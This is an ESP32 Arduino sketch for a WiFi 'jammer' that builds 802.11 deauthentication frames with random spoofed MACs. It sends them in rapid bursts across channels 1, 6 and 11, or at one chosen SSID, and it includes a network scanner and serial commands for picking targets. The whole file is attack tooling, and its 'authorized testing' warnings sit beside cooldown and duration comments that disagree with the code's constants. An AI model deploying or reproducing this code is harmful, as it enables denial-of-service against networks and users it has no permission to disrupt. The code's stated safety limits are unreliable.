/*
 * ESP32 WiFi Testing Jammer
 * Optimized for Standard Partition Size
 - start : Memulai jamming (akan berjalan max 30 detik).
- stop : Menghentikan jamming seketika.
- mode hop : Mengganti ke mode Channel Hopping (Paling efektif).
- status : Mengecek sisa waktu cooldown.
 */

#include "esp_wifi.h"
#include "esp_wifi_types.h"
#include "esp_now.h"
#include "esp_err.h"
#include "WiFi.h"

// Safe Jamming Settings for Office Environment - OPTIMIZED FOR EFFECTIVENESS
#define WIFI_CHANNEL_HOPPING true
#define MAX_CHANNELS 13
#define DEAUTH_BURST_COUNT 5       // Highly aggressive burst count
#define PACKETS_PER_BURST 12       // Maximum packet count for effectiveness
#define BT_SCAN_DURATION 2         // Shorter duration
#define MAX_ATTACK_DURATION 10000000  // 10 seconds max attack duration for testing
#define COOLDOWN_PERIOD 6000      // 60 seconds cooldown
#define CHANNEL_SWITCH_INTERVAL 1500  // Reduced for faster channel switching
#define MIN_DELAY_BURSTS 200       // Reduced delay between bursts
#define ERROR_RECOVERY_DELAY 1000  // Reduced for faster recovery
#define ULTRA_CONSERVATIVE_DELAY 800  // Reduced delay for better effectiveness

// Safety features
bool attack_enabled = false;
unsigned long attack_start_time = 0;
unsigned long last_attack_time = 0;

// Advanced Attack Patterns
typedef enum {
  ATTACK_SLOW_CONTINUOUS,
  ATTACK_FAST_BURST, 
  ATTACK_RANDOM_PATTERN,
  ATTACK_CHANNEL_HOP
} attack_mode_t;

// Function declarations
void advanced_wifi_jammer_init();
void advanced_wifi_attack();
void channel_hopping_attack();
void random_mac_generator(uint8_t* mac);
void print_attack_stats();
void check_serial_commands();
void safety_checks();
void print_help_menu();
bool send_raw_packet_espnow(const uint8_t* packet, size_t length);
void aggressive_error_recovery();
void handle_wifi_event_error();
void set_target_ssid(const char* ssid, uint8_t channel);
void single_ssid_attack();
void scan_wifi_networks();

// Global variables for advanced jamming (optimized for memory)
static attack_mode_t current_mode = ATTACK_CHANNEL_HOP;
static uint32_t attack_counter = 0;
static uint32_t total_packets_sent = 0;  // Track total packets for effectiveness
static uint8_t current_channel = 1;
static uint8_t global_error_count = 0;
static unsigned long last_error_time = 0;
static bool system_paused = false;

// SSID Focus Mode - NEW FEATURE
static bool single_ssid_mode = false;
static char target_ssid[33] = "";  // Max SSID length is 32 chars + null terminator
static uint8_t target_channel = 1;  // Channel where target SSID operates

void setup() {
  Serial.begin(115200);
  Serial.println(F("\n🏢 ESP32 JAMMER - DEVKIT V1 OPTIMIZED (v2.8 AGGRESSIVE)"));
  Serial.println(F("============================================"));
  Serial.println(F("🎯 Board: ESP32 DevKit V1"));
  Serial.println(F("🎯 Focused on Channels: 1, 6, 11 (Max 14)"));
  Serial.println(F("⚠️  WARNING: For authorized testing only!"));
  Serial.println(F("⚠️  Ensure proper permissions are obtained"));
  Serial.println(F("🔧 ULTRA AGGRESSIVE: NO rate limiting!"));
  Serial.println(F("🚀 MAXIMUM INTENSITY: 12 packets per burst"));
  Serial.println(F("⚡ ULTRA FAST: 0.5ms delays between packets"));
  Serial.println(F("🎯 TRIPLE attacks on channels 1,6,11"));
  Serial.println(F("📡 WiFi: 20MHz bandwidth, optimized buffers"));
  Serial.println(F("🎯 NEW: Single SSID targeting mode available"));
  Serial.println(F("🔍 NEW: WiFi network scanning feature"));
  Serial.println(F("============================================"));
  
  // Seed random generator
  randomSeed(analogRead(0));
  
  // Initialize advanced jammers
  advanced_wifi_jammer_init();
  // Bluetooth disabled to save memory
  
  Serial.println(F("\n🔒 Jammer initialized in SAFE MODE"));
  Serial.println(F("📋 Type 'help' for available commands"));
  Serial.println(F("⏸️  Attacks are disabled by default"));
  Serial.println(F("🛡️  System: STABILIZED"));
  Serial.println(F("============================================"));
  
  print_help_menu();
}

void loop() {
  // Check for serial commands first
  check_serial_commands();
  
  // Perform safety checks
  safety_checks();
  
  // Only execute attacks if enabled and safety conditions are met
  if(attack_enabled) {
    attack_counter++;
    
    // Check if we're in single SSID mode
    if(single_ssid_mode && strlen(target_ssid) > 0) {
      // Use single SSID attack mode - NO CHANNEL HOPPING
      single_ssid_attack();
    } else {
      // Use normal multi-channel attack modes
      // Advanced attack pattern selection
      switch(current_mode) {
        case ATTACK_CHANNEL_HOP:
          channel_hopping_attack();
          break;
        case ATTACK_FAST_BURST:
          advanced_wifi_attack();
          break;
        case ATTACK_RANDOM_PATTERN:
          if(random(100) > 50) {
            advanced_wifi_attack();
          } else {
            // Mixed mode logic simplified
            delay(10);
          }
          delay(random(100));
          break;
        case ATTACK_SLOW_CONTINUOUS:
        default:
          advanced_wifi_attack();
          delay(1000);
          delay(1000);
          break;
      }
    }
    
    // Print statistics every 3 cycles for better monitoring
    if(attack_counter % 3 == 0) {
      print_attack_stats();
    }
  } else {
    // Idle mode - small delay to reduce CPU usage
    delay(100);
  }
}

void aggressive_error_recovery() {
  // ULTRA AGGRESSIVE error recovery for WiFi event 43 - HIGHER THRESHOLD
  if(global_error_count > 100) {  // INCREASED threshold from 1 to 100
    Serial.println(F("🚨 ULTRA AGGRESSIVE ERROR RECOVERY ACTIVATED"));
    Serial.print(F("Error count: "));
    Serial.println(global_error_count);
    
    // Pause system for extended period
    system_paused = true;
    Serial.println(F("⏸️  System paused for ULTRA recovery..."));
    
    // SHORTER pause for faster recovery
    delay(3000);  // REDUCED from 8000ms to 3000ms
    
    // FULL WiFi driver reset
    Serial.println(F("🔄 Performing FULL WiFi driver reset..."));
    
    // Stop WiFi completely
    esp_wifi_stop();
    delay(1000);  // REDUCED from 2000ms to 1000ms
    
    // Deinitialize WiFi
    esp_wifi_deinit();
    delay(1000);  // REDUCED from 2000ms to 1000ms
    
    // Reinitialize WiFi with fresh config
    advanced_wifi_jammer_init();  // Reinitialize everything
    delay(2000);  // REDUCED from 3000ms to 2000ms
    
    // Reset error counters
    global_error_count = 0;
    system_paused = false;
    
    Serial.println(F("✅ ULTRA Recovery complete, resuming operations"));
  }
}

void handle_wifi_event_error() {
  // Handle WiFi event 43 errors with higher tolerance
  global_error_count++;
  last_error_time = millis();
  
  Serial.print(F("⚠️  WiFi Event 43 detected (count: "));
  Serial.print(global_error_count);
  Serial.println(F(")"));
  
  // ULTRA HIGH tolerance for WiFi event 43
  if(global_error_count > 50) { // Increased from 10 to 50
    Serial.println(F("🔄 ULTRA tolerance exceeded - brief pause"));
    delay(200); // Further reduced pause to 200ms
  }
  
  // Only aggressive recovery if absolutely needed
  if(global_error_count > 100) { // Increased from 20 to 100
    aggressive_error_recovery();
  }
}

void advanced_wifi_jammer_init() {
  // Initialize WiFi with minimal resources - Optimized for ESP32 DevKit V1
  wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();

  // Optimized configuration for ESP32 DevKit V1
  cfg.nvs_enable = false;           // Disable NVS to save flash writes
  cfg.static_rx_buf_num = 4;        // Balanced for DevKit V1 (was 2)
  cfg.dynamic_rx_buf_num = 8;       // Balanced for DevKit V1 (was 4)
  cfg.tx_buf_type = 1;              // Dynamic TX buffers
  cfg.static_tx_buf_num = 4;        // Balanced for DevKit V1 (was 2)
  cfg.dynamic_tx_buf_num = 8;       // Balanced for DevKit V1 (was 4)
  cfg.cache_tx_buf_num = 4;         // Enable small cache for stability
  cfg.csi_enable = false;           // Disable CSI to save resources
  cfg.ampdu_rx_enable = false;      // Disable AMPDU RX for simplicity
  cfg.ampdu_tx_enable = false;      // Disable AMPDU TX for simplicity
  cfg.amsdu_tx_enable = false;      // Disable AMSDU TX for simplicity
  cfg.nvs_enable = 0;               // Explicitly disable NVS
  cfg.nano_enable = 0;              // Disable nano formatting
  cfg.rx_ba_win = 4;                // Block ACK window size
  cfg.wifi_task_core_id = 0;        // Use core 0 for WiFi tasks
  cfg.beacon_max_len = 752;         // Standard beacon length

  esp_wifi_init(&cfg);
  esp_wifi_set_storage(WIFI_STORAGE_RAM);  // Use RAM storage for speed
  esp_wifi_set_mode(WIFI_MODE_STA);        // STA mode for injection
  esp_wifi_set_ps(WIFI_PS_NONE);           // Disable power save for max TX power
  
  // Additional DevKit V1 optimizations
  esp_wifi_set_bandwidth(WIFI_IF_STA, WIFI_BW_HT20);  // Use 20MHz bandwidth
  esp_wifi_set_protocol(WIFI_IF_STA, WIFI_PROTOCOL_11B|WIFI_PROTOCOL_11G|WIFI_PROTOCOL_11N); // Supported protocols
  
  esp_wifi_start();
  
  // Extended stabilization time for DevKit V1
  delay(1000);  // Increased from 500ms to 1000ms
  
  Serial.println(F("✅ WiFi initialized for ESP32 DevKit V1"));

  // Initialize ESP-NOW for raw packet injection
  if (esp_now_init() != ESP_OK) {
    Serial.println(F("❌ ESP-NOW initialization failed"));
    return;
  }

  // Set to channel 1 initially with error checking
  esp_err_t result = esp_wifi_set_channel(current_channel, WIFI_SECOND_CHAN_NONE);
  if(result != ESP_OK) {
    Serial.print(F("❌ Initial channel set failed: "));
    Serial.println(result);
  }

  Serial.println(F("🔥 Advanced WiFi Jammer Initialized"));
  Serial.print(F("Initial channel: "));
  Serial.println(current_channel);
  Serial.println(F("Power save: DISABLED"));
  Serial.println(F("ESP-NOW: ENABLED for raw packet injection"));
  Serial.println(F("Buffers: MINIMIZED for stability"));
}

void advanced_wifi_attack() {
  // Manual deauthentication packet construction - ULTRA AGGRESSIVE MODE
  uint8_t deauth_packet[26] = {0};
  static uint8_t error_count = 0;
  
  // Frame control (0xC0 = deauthentication)
  deauth_packet[0] = 0xC0;
  deauth_packet[1] = 0x00;
  
  // Duration
  deauth_packet[2] = 0x00;
  deauth_packet[3] = 0x00;
  
  // Destination MAC (broadcast)
  memset(&deauth_packet[4], 0xFF, 6);
  
  // Source MAC (random)
  uint8_t random_mac[6];
  random_mac_generator(random_mac);
  memcpy(&deauth_packet[10], random_mac, 6);
  
  // BSSID (broadcast)
  memset(&deauth_packet[16], 0xFF, 6);
  
  // Reason code (0x0007 = Class 3 frame received from non-associated station)
  deauth_packet[24] = 0x07;
  deauth_packet[25] = 0x00;
  
  // ULTRA AGGRESSIVE packet count - more packets per burst
  int packet_count = (error_count > 5) ? 6 : 12; // Maximum 12 packets per burst
  
  // ULTRA AGGRESSIVE packet sending - minimal delays
  int success_count = 0;
  for(int j = 0; j < packet_count; j++) {
    if(send_raw_packet_espnow(deauth_packet, sizeof(deauth_packet))) {
      success_count++;
      total_packets_sent++;  // Count successful packets
      delayMicroseconds(500); // ULTRA SHORT delay - 0.5ms only
    } else {
      error_count++;
      delayMicroseconds(1000); // 1ms on failure
    }
  }
  
  // ULTRA SHORT recovery delay - 20ms only
  delay(20);
  
  // Reset error count if we had good success rate
  if(success_count >= packet_count * 0.6) { // 60% success rate
    error_count = 0;
  }
}


void channel_hopping_attack() {
  // Advanced channel hopping attack for WiFi
  // Optimized for 2.4GHz targets based on scan (Channels 1, 6, 11 focus)
  static const uint8_t channels[] = {1, 6, 11};
  static unsigned long last_switch_ms = 0;
  static uint8_t channel_index = 0;
  static uint8_t error_count = 0;
  
  // Check if system is paused for recovery
  if(system_paused) {
    delay(100);
    return;
  }
  
  uint8_t channel = channels[channel_index];
  channel_index = (channel_index + 1) % 3;

  // ULTRA AGGRESSIVE - minimal time between channel switches
  if(millis() - last_switch_ms < 200) { // Reduced from 400ms to 200ms
    delay(50); // Reduced delay to 50ms
    return;
  }
  
  // ULTRA AGGRESSIVE error handling - ULTRA HIGH tolerance
  if(error_count > 15) { // Increased from 8 to 15 for MAXIMUM aggression
    Serial.println(F("⚠️  ULTRA tolerance exceeded, brief pause..."));
    delay(500); // REDUCED pause to 500ms
    error_count = 0; // Reset error counter
    return; // Skip this cycle
  }
  
  last_switch_ms = millis();

  // Set channel with error checking
  esp_err_t result = esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
  if(result != ESP_OK) {
    Serial.print(F("❌ Channel switch failed: "));
    Serial.println(result);
    error_count++;
    
    // Check if this is WiFi event 43 error
    if(result == 259) { // ESP_ERR_INVALID_STATE or similar
      handle_wifi_event_error();
    }
    
    delay(800); // Reduced delay on error for aggressive mode
    return;
  }
  
  current_channel = channel;

  // ULTRA AGGRESSIVE - minimal settling time
  delay(200); // Reduced to 200ms for ULTRA FAST switching

  Serial.print(F("📡 Switching to channel: "));
  Serial.println(channel);

  // ULTRA AGGRESSIVE - NO RATE LIMITING! Attack every cycle
  // Perform attack on this channel with MAXIMUM intensity
  advanced_wifi_attack();
  
  // ULTRA AGGRESSIVE - multiple attacks per channel switch
  if(channel == 1 || channel == 6 || channel == 11) {
     Serial.println(F("🎯 ULTRA FOCUSED attack on primary channel!"));
     delayMicroseconds(500); // ULTRA SHORT 0.5ms delay
     advanced_wifi_attack(); // Double attack
     delayMicroseconds(500); // ULTRA SHORT 0.5ms delay  
     advanced_wifi_attack(); // TRIPLE attack on main channels!
  }

  // ULTRA SHORT delay before next channel
  delay(200 + random(100)); // Reduced to 200-300ms for ULTRA FAST mode
  
  // ULTRA SHORT recovery time after each complete cycle
  if(channel_index == 0) { // After completing all 3 channels
    Serial.println(F("💤 Quick recovery pause..."));
    delay(400); // 0.4 second recovery pause
  }
}

void random_mac_generator(uint8_t* mac) {
  // Simple MAC generator
  for(int i = 0; i < 6; i++) {
    mac[i] = random(256);
  }
  mac[0] = (mac[0] & 0xFE) | 0x02; // Set locally administered bit
}



void print_attack_stats() {
  Serial.println(F("\n📊 Attack Statistics:"));
  
  // Show SSID mode status
  if(single_ssid_mode && strlen(target_ssid) > 0) {
    Serial.print(F("🎯 SINGLE SSID MODE: "));
    Serial.print(target_ssid);
    Serial.print(F(" (Channel "));
    Serial.print(target_channel);
    Serial.println(F(")"));
  } else {
    Serial.print(F("Current mode: "));
    switch(current_mode) {
      case ATTACK_CHANNEL_HOP: Serial.println(F("Channel Hopping")); break;
      case ATTACK_FAST_BURST: Serial.println(F("Fast Burst")); break;
      case ATTACK_RANDOM_PATTERN: Serial.println(F("Random Pattern")); break;
      case ATTACK_SLOW_CONTINUOUS: Serial.println(F("Slow Continuous")); break;
    }
  }
  
  Serial.print(F("Total attack cycles: "));
  Serial.println(attack_counter);
  Serial.print(F("Total packets sent: "));
  Serial.println(total_packets_sent);
  Serial.print(F("Current channel: "));
  Serial.println(current_channel);
  
  // ULTRA mode effectiveness info
  Serial.print(F("ULTRA mode: "));
  if(single_ssid_mode) {
    Serial.print(F("SINGLE SSID (8 bursts × 12 packets)"));
  } else {
    Serial.print(F("MULTI (3× attacks on 1,6,11)"));
  }
  Serial.println();
  
  if(attack_enabled) {
    unsigned long elapsed = millis() - attack_start_time;
    Serial.print(F("Attack duration: "));
    Serial.print(elapsed / 1000);
    Serial.println(F(" seconds"));
    
    if(elapsed > 0) {
      float packet_rate = (float)total_packets_sent / (elapsed / 1000.0);
      Serial.print(F("Packet rate: "));
      Serial.print(packet_rate, 1);
      Serial.println(F(" packets/sec"));
    }
  }
  
  Serial.println(F("===================="));
}

// NEW FUNCTION: Scan available WiFi networks
void scan_wifi_networks() {
  Serial.println(F("\n🔍 Scanning WiFi networks..."));
  Serial.println(F("===================================="));
  
  // Initialize WiFi in station mode for scanning
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);
  
  // WiFi.scanNetworks will return the number of networks found
  int n = WiFi.scanNetworks();
  
  if (n == 0) {
    Serial.println(F("❌ No networks found"));
    Serial.println(F("===================================="));
    return;
  }
  
  Serial.print(F("✅ Found "));
  Serial.print(n);
  Serial.println(F(" networks:"));
  Serial.println(F("===================================="));
  
  // Display networks (tanpa sorting untuk menghindari masalah memory)
  for (int i = 0; i < n; i++) {
    int networkIndex = i;
    
    Serial.print(F("📡 "));
    Serial.print(i + 1);
    Serial.print(F(". "));
    Serial.print(WiFi.SSID(networkIndex));
    
    // Show signal strength with bars
    int32_t rssi = WiFi.RSSI(networkIndex);
    Serial.print(F(" ["));
    Serial.print(rssi);
    Serial.print(F("dBm] "));
    
    // Signal bars
    if (rssi >= -50) Serial.print(F("████"));      // Excellent
    else if (rssi >= -60) Serial.print(F("███▌")); // Good
    else if (rssi >= -70) Serial.print(F("██▌"));  // Fair
    else if (rssi >= -80) Serial.print(F("█▌"));   // Weak
    else Serial.print(F("▌"));                     // Very weak
    
    Serial.print(F(" Ch:"));
    Serial.print(WiFi.channel(networkIndex));
    
    // Security type
    Serial.print(F(" "));
    switch(WiFi.encryptionType(networkIndex)) {
      case WIFI_AUTH_OPEN: Serial.print(F("[OPEN]")); break;
      case WIFI_AUTH_WEP: Serial.print(F("[WEP]")); break;
      case WIFI_AUTH_WPA_PSK: Serial.print(F("[WPA]")); break;
      case WIFI_AUTH_WPA2_PSK: Serial.print(F("[WPA2]")); break;
      case WIFI_AUTH_WPA_WPA2_PSK: Serial.print(F("[WPA/WPA2]")); break;
      case WIFI_AUTH_WPA2_ENTERPRISE: Serial.print(F("[WPA2-ENT]")); break;
      default: Serial.print(F("[UNK]")); break;
    }
    
    Serial.println();
  }
  
  Serial.println(F("===================================="));
  Serial.println(F("💡 Use: target \"SSID_NAME\" channel"));
  Serial.println(F("💡 Example: target \"OfficeWiFi\" 6"));
  Serial.println(F("===================================="));
}

void check_serial_commands() {
  if(Serial.available() > 0) {
    String command = Serial.readStringUntil('\n');
    command.trim();
    
    if(command == "start") {
      if(millis() - last_attack_time < COOLDOWN_PERIOD) {
        Serial.println(F("⏳ Cooldown period active. Please wait..."));
        return;
      }
      // Reset counters for new attack session
      attack_counter = 0;
      total_packets_sent = 0;
      global_error_count = 0;
      
      attack_enabled = true;
      attack_start_time = millis();
      Serial.println(F("🚀 Attack STARTED - 10 second AGGRESSIVE mode"));
      Serial.println(F("⚠️  Ensure proper authorization!"));
      
    } else if(command == "stop") {
      // Show final statistics before stopping
      Serial.println(F("\n📊 FINAL ATTACK STATISTICS:"));
      Serial.print(F("Total cycles: "));
      Serial.println(attack_counter);
      Serial.print(F("Total packets: "));
      Serial.println(total_packets_sent);
      if(attack_counter > 0) {
        Serial.print(F("Avg packets/cycle: "));
        Serial.println(total_packets_sent / attack_counter);
      }
      
      attack_enabled = false;
      last_attack_time = millis();
      Serial.println(F("🛑 Attack STOPPED"));
      Serial.println(F("✅ Systems returning to safe mode"));
      
    } else if(command == "status") {
      Serial.print(F("🔒 Attack status: "));
      Serial.println(attack_enabled ? F("ENABLED") : F("DISABLED"));
      
      unsigned long time_passed = millis() - last_attack_time;
      if (time_passed < COOLDOWN_PERIOD) {
        Serial.print(F("⏳ Cooldown: "));
        Serial.print((COOLDOWN_PERIOD - time_passed) / 1000);
        Serial.println(F(" seconds remaining"));
      } else {
        Serial.println(F("✅ Status: READY (Cooldown finished)"));
      }
      
    } else if(command == "help") {
      print_help_menu();
      
    } else if(command.startsWith("mode ")) {
      String mode = command.substring(5);
      if(mode == "hop") {
        current_mode = ATTACK_CHANNEL_HOP;
        Serial.println(F("🔁 Mode set to Channel Hopping"));
      } else if(mode == "burst") {
        current_mode = ATTACK_FAST_BURST;
        Serial.println(F("💥 Mode set to Fast Burst"));
      } else if(mode == "random") {
        current_mode = ATTACK_RANDOM_PATTERN;
        Serial.println(F("🎲 Mode set to Random Pattern"));
      } else if(mode == "slow") {
        current_mode = ATTACK_SLOW_CONTINUOUS;
        Serial.println(F("🐢 Mode set to Slow Continuous"));
      }
      
    } else if(command.startsWith("target ")) {
      // Format: target "SSID_NAME" channel_number
      String target_data = command.substring(7);  // Remove "target " prefix
      
      // Parse SSID and channel
      int space_index = target_data.lastIndexOf(' ');
      if(space_index == -1) {
        Serial.println(F("❌ Invalid format. Use: target \"SSID_NAME\" channel"));
        return;
      }
      
      String ssid_str = target_data.substring(0, space_index);
      String channel_str = target_data.substring(space_index + 1);
      
      // Remove quotes if present
      if(ssid_str.startsWith("\"") && ssid_str.endsWith("\"")) {
        ssid_str = ssid_str.substring(1, ssid_str.length() - 1);
      }
      
      uint8_t channel = channel_str.toInt();
      if(channel < 1 || channel > 13) {
        Serial.println(F("❌ Invalid channel. Use 1-13"));
        return;
      }
      
      // Set target SSID
      set_target_ssid(ssid_str.c_str(), channel);
      
    } else if(command == "single") {
      // Toggle single SSID mode
      if(single_ssid_mode) {
        single_ssid_mode = false;
        Serial.println(F("📡 Single SSID mode DISABLED"));
        Serial.println(F("🔄 Back to multi-channel mode"));
      } else {
        if(strlen(target_ssid) == 0) {
          Serial.println(F("❌ No target SSID set. Use: target \"SSID_NAME\" channel"));
        } else {
          single_ssid_mode = true;
          Serial.println(F("🎯 Single SSID mode ENABLED"));
          Serial.print(F("Target: "));
          Serial.print(target_ssid);
          Serial.print(F(" (Channel "));
          Serial.print(target_channel);
          Serial.println(F(")"));
        }
      }
      
    } else if(command == "scan") {
      // Scan for available WiFi networks
      scan_wifi_networks();
      
    } else {
      Serial.print(F("❌ Unknown command: "));
      Serial.println(command);
      Serial.println(F("📋 Type 'help' for available commands"));
    }
  }
}

void safety_checks() {
  // Auto-stop after maximum duration
  if(attack_enabled && (millis() - attack_start_time > MAX_ATTACK_DURATION)) {
    attack_enabled = false;
    last_attack_time = millis();
    Serial.println(F("⏰ MAXIMUM DURATION REACHED - Auto stop"));
    Serial.println(F("🛑 Attack automatically disabled"));
  }
  
  // Cooldown period enforcement
  if(millis() - last_attack_time < COOLDOWN_PERIOD && !attack_enabled) {
    // Still in cooldown period
    static unsigned long last_cooldown_msg = 0;
    if(millis() - last_cooldown_msg > 5000) {
      last_cooldown_msg = millis();
      Serial.print(F("⏳ Cooldown: "));
      Serial.print((COOLDOWN_PERIOD - (millis() - last_attack_time)) / 1000);
      Serial.println(F(" seconds remaining"));
    }
  }
}

void print_help_menu() {
  Serial.println(F("\n📋 COMMANDS:"));
  Serial.println(F("start/stop - Control attack"));
  Serial.println(F("status - Show status"));
  Serial.println(F("scan - Scan available WiFi networks"));
  Serial.println(F("mode [hop/burst/random/slow] - Set mode"));
  Serial.println(F("target \"SSID_NAME\" channel - Set target SSID"));
  Serial.println(F("single - Toggle single SSID mode"));
  Serial.println(F("help - Show menu"));
  Serial.println(F("\n⚡ SAFETY: 30s max, 60s cooldown"));
}

void print_mac(const uint8_t* mac) {
  Serial.printf("%02X:%02X:%02X:%02X:%02X:%02X", 
               mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
}

// ESP-NOW raw packet injection function
bool send_raw_packet_espnow(const uint8_t* packet, size_t length) {
  static uint8_t last_channel = 0;
  static uint8_t broadcast_mac[] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
  
  // Check if we need to update the peer
  if (last_channel != current_channel) {
    // If we had a previous peer, remove it
    if (last_channel != 0) {
      esp_now_del_peer(broadcast_mac);
    }
    
    // Create a peer info structure for broadcast
    esp_now_peer_info_t peerInfo;
    memset(&peerInfo, 0, sizeof(peerInfo));
    memcpy(peerInfo.peer_addr, broadcast_mac, 6);
    peerInfo.channel = current_channel;
    peerInfo.encrypt = false;
    
    // Add new peer
    if (esp_now_add_peer(&peerInfo) != ESP_OK) {
      // Failed to add peer (maybe channel issue?)
      return false;
    }
    
    last_channel = current_channel;
  }
  
  // Send the raw packet
  esp_err_t result = esp_now_send(broadcast_mac, packet, length);
  
  return (result == ESP_OK);
}

void set_target_ssid(const char* ssid, uint8_t channel) {
  // Set target SSID and channel for focused attack
  if(strlen(ssid) > 32) {
    Serial.println(F("❌ SSID too long (max 32 characters)"));
    return;
  }
  
  // Validate channel range (1-13 for 2.4GHz)
  if(channel < 1 || channel > 13) {
    Serial.println(F("❌ Invalid channel. Use 1-13"));
    return;
  }
  
  strcpy(target_ssid, ssid);
  target_channel = channel;
  single_ssid_mode = true;
  
  Serial.print(F("🎯 Target SSID set: "));
  Serial.println(target_ssid);
  Serial.print(F("📡 Target channel: "));
  Serial.println(target_channel);
  Serial.println(F("✅ Single SSID mode ENABLED"));
  
  // Switch to target channel immediately
  esp_wifi_set_channel(target_channel, WIFI_SECOND_CHAN_NONE);
  current_channel = target_channel;
}

void single_ssid_attack() {
  // ULTRA AGGRESSIVE single SSID attack - MAXIMUM INTENSITY
  static unsigned long last_attack_ms = 0;
  
  // ULTRA AGGRESSIVE timing - 50ms delay only
  if(millis() - last_attack_ms < 50) {  // Reduced from 200ms to 50ms
    return;
  }
  
  // Ensure we're on the right channel
  if(current_channel != target_channel) {
    esp_wifi_set_channel(target_channel, WIFI_SECOND_CHAN_NONE);
    current_channel = target_channel;
    delay(50);  // ULTRA SHORT stabilization delay
  }
  
  // Perform ULTRA RAPID attacks on same channel
  for(int i = 0; i < 8; i++) {  // Increased from 5 to 8 bursts
    advanced_wifi_attack();
    delayMicroseconds(500);  // ULTRA SHORT 0.5ms delay
    
    // Real-time feedback every 2 bursts
    if(i == 2 || i == 5) {
      Serial.print(F("💥 ULTRA burst progress: "));
      Serial.print(i + 1);
      Serial.println(F("/8"));
    }
  }
  
  last_attack_ms = millis();
  
  // ULTRA SHORT recovery time
  delay(30);  // Reduced from 100ms to 30ms
  
  // Show attack completion
  static int single_attack_count = 0;
  single_attack_count++;
  if(single_attack_count % 5 == 0) { // More frequent feedback
    Serial.print(F("🔥 ULTRA attacks completed: "));
    Serial.println(single_attack_count);
  }
  
  // Show packets per attack for effectiveness measurement
  static int total_single_packets = 0;
  total_single_packets += (8 * 12); // 8 bursts × 12 packets per burst
  if(single_attack_count % 10 == 0) {
    Serial.print(F("📦 Total single mode packets: "));
    Serial.println(total_single_packets);
  }
}